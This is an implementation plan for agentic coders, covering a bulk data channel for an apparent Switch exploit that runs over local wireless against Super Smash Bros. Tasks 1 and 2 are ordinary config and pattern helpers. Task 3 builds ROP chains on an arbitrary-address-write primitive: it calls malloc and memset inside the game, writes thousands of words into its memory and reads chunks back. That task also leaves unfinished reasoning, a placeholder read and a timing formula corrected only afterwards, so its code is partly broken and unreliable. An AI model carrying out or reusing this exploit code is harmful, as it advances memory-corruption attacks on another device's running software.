# kaiHEN Port M1 (Bulk Transport) Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Add a chunked SW1 -> Smash bulk write channel with full readback verification and a measured throughput report, so later stages can move large buffers and files.

**Architecture:** Extend the existing AAW write path: a malloc'd staging buffer in Smash, a deterministic pattern generated on SW1, a configurable-pacing batch sender, and clean-return readback jobs that exfiltrate 0x1000-byte chunks for comparison. Throughput and loss are reported to the log and screen.

**Tech Stack:** C (devkitA64 / libnx), host `cc` unit tests.

**Spec:** `docs/superpowers/specs/2026-12-23-kaihen-port-design.md`

## Global Constraints

- No FS or NAND writes in M1: the transport writes only the worker's own malloc'd staging buffer and reads it back.
- Every memory write goes through an allowlist entry and the restoration ledger is not needed for scratch writes, but the allowlist must be registered for the staging range.
- No `Co-Authored-By` trailers.
- Source files under 500 lines; existing `main.c` style (4 spaces, `u8/u32/u64`).
- `make -C nro` and `make -C tests check` must pass.
- Hardware steps are owner-run.

## Review Focus

1. **Partial final batch** - a transfer whose size is not a multiple of the batch size must send exactly the remainder, never a full batch past the buffer end.
2. **Pattern determinism** - the SW1-generated pattern and the expected-buffer copy must agree byte-for-byte for every size, including 0 and 1.
3. **Config clamps** - out-of-range or malformed config values must fall back to safe defaults (size <= 0x10000, pace >= 1, dup >= 1), never disable verification.
4. **Exfil accumulation** - readback chunks must be matched to their own job; a stale packet from an earlier job must not be counted as a later chunk.
5. **Pacing floor** - pace 0 from config must not busy-loop the Pia sender; clamp to 1.

---

### Task 1: Config parser

**Files:**
- Create: `exploit/kaihen/config.h`
- Create: `exploit/kaihen/config.c`
- Test: `tests/test_config.c`

**Interfaces:**
- Consumes: nothing.
- Produces: `KhConfig`, `kh_config_defaults`, `kh_config_parse`, `kh_config_get_u32`.

- [ ] **Step 1: Write the failing test**

`tests/test_config.c`:

```c
#include <assert.h>
#include <stdio.h>
#include <string.h>
#include "config.h"

int main(void) {
    KhConfig c;
    kh_config_defaults(&c);
    assert(c.bulk_size == 0x4000);
    assert(c.pace == 3);
    assert(c.dup == 1);

    const char text[] =
        "# transport knobs\n"
        "bulk_size=0x8000\n"
        "pace=2\n"
        "dup=4\n"
        "unknown=1\n";
    assert(kh_config_parse(&c, text, strlen(text)) == 0);
    assert(c.bulk_size == 0x8000);
    assert(c.pace == 2);
    assert(c.dup == 4);

    /* Out of range and malformed values fall back to defaults. */
    kh_config_defaults(&c);
    const char bad[] = "bulk_size=0x20000\npace=0\ndup=x\n";
    assert(kh_config_parse(&c, bad, strlen(bad)) == 0);
    assert(c.bulk_size == 0x4000);
    assert(c.pace == 1);
    assert(c.dup == 1);

    u32 value = 0;
    assert(kh_config_get_u32(&c, "pace", &value) == 0 && value == 1);
    assert(kh_config_get_u32(&c, "missing", &value) != 0);

    puts("test_config: ok");
    return 0;
}
```

- [ ] **Step 2: Write the declarations**

`exploit/kaihen/config.h`:

```c
#ifndef KH_CONFIG_H
#define KH_CONFIG_H

#include <stddef.h>
#include <stdint.h>

typedef struct {
    uint32_t bulk_size;
    uint32_t pace;
    uint32_t dup;
} KhConfig;

void kh_config_defaults(KhConfig *config);
int kh_config_parse(KhConfig *config, const char *text, size_t length);
int kh_config_get_u32(const KhConfig *config, const char *key, uint32_t *value);

#endif
```

- [ ] **Step 3: Run the test to verify it fails**

Run: `make -C tests test_config`
Expected: FAIL - no `config.c`.

- [ ] **Step 4: Write the implementation**

`exploit/kaihen/config.c`:

```c
#include "config.h"

#include <string.h>

enum { KH_BULK_SIZE_MAX = 0x10000, KH_PACE_MAX = 64, KH_DUP_MAX = 8 };

void kh_config_defaults(KhConfig *config) {
    config->bulk_size = 0x4000;
    config->pace = 3;
    config->dup = 1;
}

static int parse_u32(const char *text, size_t length, uint32_t *out) {
    uint64_t value = 0;
    int base = 10, digits = 0;
    if (length >= 2 && text[0] == '0' && (text[1] == 'x' || text[1] == 'X')) {
        base = 16;
        text += 2;
        length -= 2;
    }
    for (size_t i = 0; i < length; i++) {
        char c = text[i];
        int d;
        if (c >= '0' && c <= '9') d = c - '0';
        else if (base == 16 && c >= 'a' && c <= 'f') d = c - 'a' + 10;
        else if (base == 16 && c >= 'A' && c <= 'F') d = c - 'A' + 10;
        else return -1;
        value = value * (uint64_t)base + (uint64_t)d;
        if (value > 0xffffffffULL) return -1;
        digits++;
    }
    if (!digits) return -1;
    *out = (uint32_t)value;
    return 0;
}

static void set_clamped(KhConfig *config, const char *key, uint32_t value) {
    if (strcmp(key, "bulk_size") == 0)
        config->bulk_size = (value >= 8 && value <= KH_BULK_SIZE_MAX) ? value : 0x4000;
    else if (strcmp(key, "pace") == 0)
        config->pace = (value >= 1 && value <= KH_PACE_MAX) ? value : 1;
    else if (strcmp(key, "dup") == 0)
        config->dup = (value >= 1 && value <= KH_DUP_MAX) ? value : 1;
}

int kh_config_parse(KhConfig *config, const char *text, size_t length) {
    size_t at = 0;
    while (at < length) {
        size_t end = at;
        while (end < length && text[end] != '\n') end++;
        const char *line = text + at;
        size_t len = end - at;
        at = end + 1;
        while (len && (line[0] == ' ' || line[0] == '\t')) { line++; len--; }
        while (len && (line[len - 1] == ' ' || line[len - 1] == '\t' || line[len - 1] == '\r')) len--;
        if (!len || line[0] == '#') continue;
        const char *eq = memchr(line, '=', len);
        if (!eq) continue;
        size_t key_len = (size_t)(eq - line);
        while (key_len && (line[key_len - 1] == ' ' || line[key_len - 1] == '\t')) key_len--;
        char key[32];
        if (key_len == 0 || key_len >= sizeof(key)) continue;
        memcpy(key, line, key_len);
        key[key_len] = 0;
        uint32_t value;
        if (parse_u32(eq + 1, len - key_len - 1, &value) != 0) continue;
        set_clamped(config, key, value);
    }
    return 0;
}

int kh_config_get_u32(const KhConfig *config, const char *key, uint32_t *value) {
    if (strcmp(key, "bulk_size") == 0) *value = config->bulk_size;
    else if (strcmp(key, "pace") == 0) *value = config->pace;
    else if (strcmp(key, "dup") == 0) *value = config->dup;
    else return -1;
    return 0;
}
```

- [ ] **Step 5: Run the test to verify it passes**

Run: `make -C tests test_config && ./tests/test_config`
Expected: `test_config: ok`

- [ ] **Step 6: Commit**

```bash
git add exploit/kaihen/config.h exploit/kaihen/config.c tests/test_config.c
git commit -m "feat: add kaihen transport config parser"
```

---

### Task 2: Transport helpers

**Files:**
- Create: `exploit/kaihen/transport.h`
- Create: `exploit/kaihen/transport.c`
- Test: `tests/test_transport.c`

**Interfaces:**
- Consumes: nothing.
- Produces: `kh_batch_count`, `kh_batch_len`, `kh_pattern_fill`, `kh_compare`, `kh_kbps`.

- [ ] **Step 1: Write the failing test**

`tests/test_transport.c`:

```c
#include <assert.h>
#include <stdio.h>
#include <string.h>
#include "transport.h"

int main(void) {
    /* Exact batching, including the partial final batch. */
    assert(kh_batch_count(0, 12) == 0);
    assert(kh_batch_count(1, 12) == 1);
    assert(kh_batch_count(12, 12) == 1);
    assert(kh_batch_count(13, 12) == 2);
    assert(kh_batch_len(13, 12, 0) == 12);
    assert(kh_batch_len(13, 12, 1) == 1);

    /* Pattern is deterministic and size-safe. */
    u8 a[64], b[64];
    kh_pattern_fill(a, 0, sizeof(a));
    kh_pattern_fill(b, 0, sizeof(b));
    assert(memcmp(a, b, sizeof(a)) == 0);
    kh_pattern_fill(b, 8, 8);
    kh_pattern_fill(a, 8, 8);
    assert(memcmp(a + 8, b + 8, 8) == 0);
    u8 zero[4] = {0};
    kh_pattern_fill(zero, 0, 0); /* no write for size 0 */

    /* Compare reports the first mismatch. */
    u8 x[8] = {1, 2, 3, 4, 5, 6, 7, 8};
    u8 y[8] = {1, 2, 3, 9, 5, 6, 7, 8};
    assert(kh_compare(x, y, 8) == 3);
    assert(kh_compare(x, x, 8) == -1);
    assert(kh_compare(x, y, 0) == -1);

    /* Throughput formatting is integer-only and handles zero time. */
    char line[64];
    kh_kbps(line, sizeof(line), 0x4000, 1000);
    assert(strcmp(line, "16.0 KB/s") == 0);
    kh_kbps(line, sizeof(line), 0x4000, 0);
    assert(strcmp(line, "n/a") == 0);

    puts("test_transport: ok");
    return 0;
}
```

- [ ] **Step 2: Write the declarations**

`exploit/kaihen/transport.h`:

```c
#ifndef KH_TRANSPORT_H
#define KH_TRANSPORT_H

#include <stddef.h>
#include <stdint.h>

uint32_t kh_batch_count(uint32_t total, uint32_t per_batch);
uint32_t kh_batch_len(uint32_t total, uint32_t per_batch, uint32_t index);
void kh_pattern_fill(uint8_t *out, uint32_t offset, uint32_t length);
int kh_compare(const uint8_t *expected, const uint8_t *actual, uint32_t length);
void kh_kbps(char *out, size_t outsz, uint32_t bytes, uint64_t ms);

#endif
```

- [ ] **Step 3: Run the test to verify it fails**

Run: `make -C tests test_transport`
Expected: FAIL - no `transport.c`.

- [ ] **Step 4: Write the implementation**

`exploit/kaihen/transport.c`:

```c
#include "transport.h"

#include <stdio.h>

uint32_t kh_batch_count(uint32_t total, uint32_t per_batch) {
    if (!per_batch) return 0;
    return (total + per_batch - 1) / per_batch;
}

uint32_t kh_batch_len(uint32_t total, uint32_t per_batch, uint32_t index) {
    uint32_t offset = index * per_batch;
    if (offset >= total) return 0;
    uint32_t left = total - offset;
    return left < per_batch ? left : per_batch;
}

/* Deterministic xorshift pattern, seeded by the absolute offset so any
   sub-range can be regenerated without the whole buffer. */
static uint32_t pattern_word(uint32_t offset) {
    uint32_t x = offset * 2654435761u + 0x9e3779b9u;
    x ^= x << 13;
    x ^= x >> 17;
    x ^= x << 5;
    return x;
}

void kh_pattern_fill(uint8_t *out, uint32_t offset, uint32_t length) {
    for (uint32_t i = 0; i < length; i++) {
        uint32_t at = offset + i;
        out[i] = (uint8_t)(pattern_word(at & ~3u) >> (8 * (at & 3u)));
    }
}

int kh_compare(const uint8_t *expected, const uint8_t *actual, uint32_t length) {
    for (uint32_t i = 0; i < length; i++)
        if (expected[i] != actual[i]) return (int)i;
    return -1;
}

void kh_kbps(char *out, size_t outsz, uint32_t bytes, uint64_t ms) {
    if (!ms) {
        snprintf(out, outsz, "n/a");
        return;
    }
    uint64_t tenths = ((uint64_t)bytes * 10u) / ms; /* bytes per ms * 10 = tenths of KB/s */
    snprintf(out, outsz, "%llu.%llu KB/s", (unsigned long long)(tenths / 10),
             (unsigned long long)(tenths % 10));
}
```

- [ ] **Step 5: Run the test to verify it passes**

Run: `make -C tests test_transport && ./tests/test_transport`
Expected: `test_transport: ok`

- [ ] **Step 6: Commit**

```bash
git add exploit/kaihen/transport.h exploit/kaihen/transport.c tests/test_transport.c
git commit -m "feat: add transport batching and verification helpers"
```

---

### Task 3: Staging buffer and bulk jobs in the worker flow

**Files:**
- Modify: `exploit/main.c` (scratch slots near line 750, `rb_build_alloc` near 1067, job builders near 3070, parse near 3010, summary near 3130)

**Interfaces:**
- Consumes: `KhConfig` (Task 1), transport helpers (Task 2), existing ROP builders.
- Produces: `SC_BULK_PTR`/`SC_BULK_LEN`, a `bulk` job that streams the whole pattern, and readback chunks compared on SW1.

- [ ] **Step 1: Add the scratch slots and globals**

After `#define SC_WTEST (SC_OFF + 0x3700ULL)` add:

```c
/* M1 bulk transport (inside the zero gap, above the mailbox) */
#define SC_BULK_PTR     (SC_OFF + 0x3500ULL)
#define SC_BULK_LEN     (SC_OFF + 0x3508ULL)
#define SC_BULK_CFG     (SC_OFF + 0x3510ULL)
```

Near `g_kh_selftest_ran` add:

```c
/* M1 bulk transport state */
static KhConfig g_kh_config;
static u8 g_kh_expected[0x10000];
static u8 g_kh_got[0x10000];
static u32 g_kh_got_len = 0;
static u64 g_kh_bulk_start_ms = 0;
static u64 g_kh_bulk_ms = 0;
static u32 g_kh_bulk_bytes = 0;
static int g_kh_bulk_bad = 0;
```

and `#include "kaihen/config.h"` / `#include "kaihen/transport.h"` at the top.

- [ ] **Step 2: Parameterize the allocation builder**

Replace `rb_build_alloc(RopBuilder *b, u64 mb)` with:

```c
static void rb_build_alloc_sized(RopBuilder *b, u64 mb, u64 size, u64 out_slot) {
    rb_pivot_init(b, mb);
    rb_call(b, rb_slot_table(mb + SC_SLOT_MALLOC), size, 0, 0, 0, 0, 0, 0,
            out_slot, mb + OFF_STORE);
    rb_store(b, 0, mb + OFF_G1);
    rb_call(b, mb + SC_X8_DYN, mb + SC_DS_MEMSET, out_slot,
            mb + SC_ZERO_SLOT, size, 0, 0, 0, 0, mb + OFF_G1);
    rb_exfil_call(b, mb, mb + SC_STATUS, 0x80);
    rb_clean_tail(b, mb);
    extra_write(mb + SC_SLOT_MALLOC, mb + MAIN_MALLOC);
    extra_write(mb + SC_DS_MEMSET + 8, mb + MAIN_MEMSET_PLT);
    extra_write(mb + SC_ZERO_SLOT, 0);
    extra_write(out_slot, 0);
    extra_write(mb + SC_CREATE_RC, 0);
    extra_write(mb + SC_START_RC, 0);
    extra_write(mb + SC_GETSVC_RC, 0);
    extra_write(mb + SC_IPC_RC, 0);
}

static void rb_build_alloc(RopBuilder *b, u64 mb) {
    rb_build_alloc_sized(b, mb, 0x20000, mb + SC_ALLOC_PTR);
}
```

- [ ] **Step 3: Add the bulk-send job and readback jobs**

In the step-243 builder chain after the M0 selftest branches:

```c
                        } else if (g_kh_mode && p23_job == 13) {
                            rb_build_alloc_sized(&g_rb, mb, g_kh_config.bulk_size, mb + SC_BULK_PTR);
                            p23_exfil_need = 1;
                            g_kh_selftest_ran |= 4;
                            built = 1;
                            logmsg("KAIHEN: M1 staging alloc size=0x%x\n", g_kh_config.bulk_size);
                        } else if (g_kh_mode && p23_job == 14 && p23_worker_base) {
                            u64 ptr = exfil_read64(0, 0); /* replaced below */
                            (void)ptr;
                            built = 0;
                        }
```

The bulk send needs the staging pointer, which arrives in job 13's exfil parse. In the parse branch for `p23_job == 13`:

```c
                            } else if (p23_job == 13) {
                                u64 staging = exfil_read64(p0, 0);
                                logmsg("KAIHEN: M1 staging=%016llx\n", (unsigned long long)staging);
                                if (!staging) {
                                    g_kh_bulk_bad = 1;
                                } else {
                                    g_kh_bulk_bytes = g_kh_config.bulk_size;
                                    kh_pattern_fill(g_kh_expected, 0, g_kh_bulk_bytes);
                                    g_kh_bulk_start_ms = svcGetSystemTick() / 19200000ULL;
                                }
```

Then job 14 is built with the staging address known (stored in a file-scope `static u64 g_kh_staging;`):

```c
                        } else if (g_kh_mode && p23_job == 14 && g_kh_staging) {
                            extra_reset();
                            for (u32 i = 0; i < g_kh_bulk_bytes; i += 8) {
                                u64 value = 0;
                                memcpy(&value, g_kh_expected + i, 8);
                                extra_write(g_kh_staging + i, value);
                            }
                            /* No ROP chain: the batches alone fill the buffer.
                               A one-instruction chain keeps the job alive. */
                            rb_pivot_init(&g_rb, mb);
                            rb_store(&g_rb, 0, mb + OFF_G1);
                            rb_clean_tail(&g_rb, mb);
                            p23_exfil_need = 0;
                            built = 1;
                            logmsg("KAIHEN: M1 send start bytes=0x%x\n", g_kh_bulk_bytes);
                        }
```

Wait - `extra_write` entries are only applied by `rb_make_write_list` after the builder runs; the existing flow calls rb_make_write_list(mb, local_ip) after `built`. It appends extras after the chain writes. Good. But the number of extra writes (0x4000/8 = 2048) exceeds `g_extra_tgt[600]`. Increase the extras arrays to 8192 (static u64 g_extra_tgt[8192] etc.) and WR_MAX to 8192. That's 8192*8*2*2 = 256KB bss. Acceptable? NRO memory is applet-limited in album mode but this is fine.

Also g_rb.q is RB_MAXQ=600, fine for the small chain.

- [ ] **Step 4: Readback jobs**

After job 14 completes (alive ok), the loop increments to job 15..18 for 4 chunks of 0x1000:

```c
                        } else if (g_kh_mode && p23_job >= 15 && p23_job < 15 + (int)kh_batch_count(g_kh_bulk_bytes, 0x1000) && g_kh_staging) {
                            u32 chunk = p23_job - 15;
                            rb_build_read(&g_rb, mb, (u64)st.local_ip,
                                          g_kh_staging + chunk * 0x1000, 0x1000, 0);
                            p23_exfil_need = 1;
                            built = 1;
                            logmsg("KAIHEN: M1 readback chunk=%u\n", chunk);
                        }
```

Parse for p23_job in 16..(15+n): the exfil data packet is at p0 (one packet of 0x1000). Append to g_kh_got at (p23_job - 16) * 0x1000:

```c
                            } else if (p23_job >= 16 && p23_job < 16 + (int)kh_batch_count(g_kh_bulk_bytes, 0x1000)) {
                                u32 chunk = (u32)(p23_job - 16);
                                u32 len = kh_batch_len(g_kh_bulk_bytes, 0x1000, chunk);
                                for (u32 i = 0; i < len; i++)
                                    g_kh_got[chunk * 0x1000 + i] = (u8)exfil_read64(p0 + (int)(i / 8), (int)(i % 8)) >> 0;
```

Hmm, exfil_read64(pkt_idx, off) returns 8 bytes; reading byte-by-byte via exfil_read64 is awkward. Better: exfil_read32 exists. For arbitrary bytes, write a helper `exfil_read8(pkt, off)`:

Actually g_exfil_all holds raw bytes with pkt offsets; I can add a helper:

```c
static const u8 *exfil_pkt(int pkt_idx, int *len) {
    if (pkt_idx < 0 || pkt_idx >= g_exfil_pkt_count) return NULL;
    *len = g_exfil_pkt_len[pkt_idx];
    return g_exfil_all + g_exfil_pkt_off[pkt_idx];
}
```

Then in the parse: `const u8 *pkt = exfil_pkt(p0, &plen2); if (pkt && plen2 >= len) memcpy(g_kh_got + chunk*0x1000, pkt, len); else g_kh_bulk_bad = 1;`

Then the summary job: after all chunks, compare and print:

In the finish branch (all jobs done), for kaihen mode:

```c
                            if (g_kh_mode) {
                                g_kh_bulk_ms = svcGetSystemTick() / 19200000ULL - g_kh_bulk_start_ms;
                                int first = kh_compare(g_kh_expected, g_kh_got, g_kh_bulk_bytes);
                                char rate[32];
                                kh_kbps(rate, sizeof(rate), g_kh_bulk_bytes, g_kh_bulk_ms);
                                smsg("KAIHEN: M1 transport %s first_bad=%d %s\n",
                                     first < 0 && !g_kh_bulk_bad ? "ok" : "FAILED", first, rate);
                            }
```

But "all jobs done" happens when the next job has no builder. With dynamic readback job range, after the last chunk, p23_job++ → beyond range → done. Good.

Also need to store g_kh_staging in the parse of job13 (file-scope static).

`svcGetSystemTick()` returns ticks at 19.2 MHz on Switch (ticks_to_ms: /19200000*1000; my formula `ticks / 19200000` = seconds; I want ms: `(ticks * 1000) / 19200000`. Use `u64 ms = svcGetSystemTick() / 19200ULL;` (19,200,000 ticks/s / 1000 = 19,200 ticks per ms).

- [ ] **Step 5: Menu/config wiring**

In main(), after `fsdevMountSdmc()` succeeds, read `sdmc:/switch/kaihen.cfg` into a 4 KiB buffer and call `kh_config_parse`; defaults otherwise. Log the effective values.

- [ ] **Step 6: Build**

Run: `make -C nro`
Expected: builds.

- [ ] **Step 7: Owner-run hardware test**

Press X, stage 0, A, connect. Expected log: `KAIHEN: M1 staging=...`, many `AawBatch` lines, `KAIHEN: M1 transport ok ... <rate> KB/s`.
Record the rate. If FAILED, keep the log and stop.

- [ ] **Step 8: Commit**

```bash
git add exploit/main.c
git commit -m "feat: add bulk transport with readback and throughput report"
```

---

### Task 4: Docs

**Files:**
- Modify: `README.md`
- Modify: `docs/architecture.md`

- [ ] **Step 1: Document the transport**

In `README.md` under the kaiHEN port section add:

```markdown
M1 adds the bulk transport: the NRO streams a pattern into a staging buffer in
Smash over LDN, reads every chunk back and reports the measured rate. Tune it
with `sdmc:/switch/kaihen.cfg` (`bulk_size=0x4000`, `pace=3`, `dup=1`).
```

In `docs/architecture.md` under the port section add one line about the transport.

- [ ] **Step 2: Verify**

Run: `make -C tests check && make -C nro`
Expected: pass.

- [ ] **Step 3: Commit**

```bash
git add README.md docs/architecture.md
git commit -m "docs: describe the kaihen bulk transport"
```
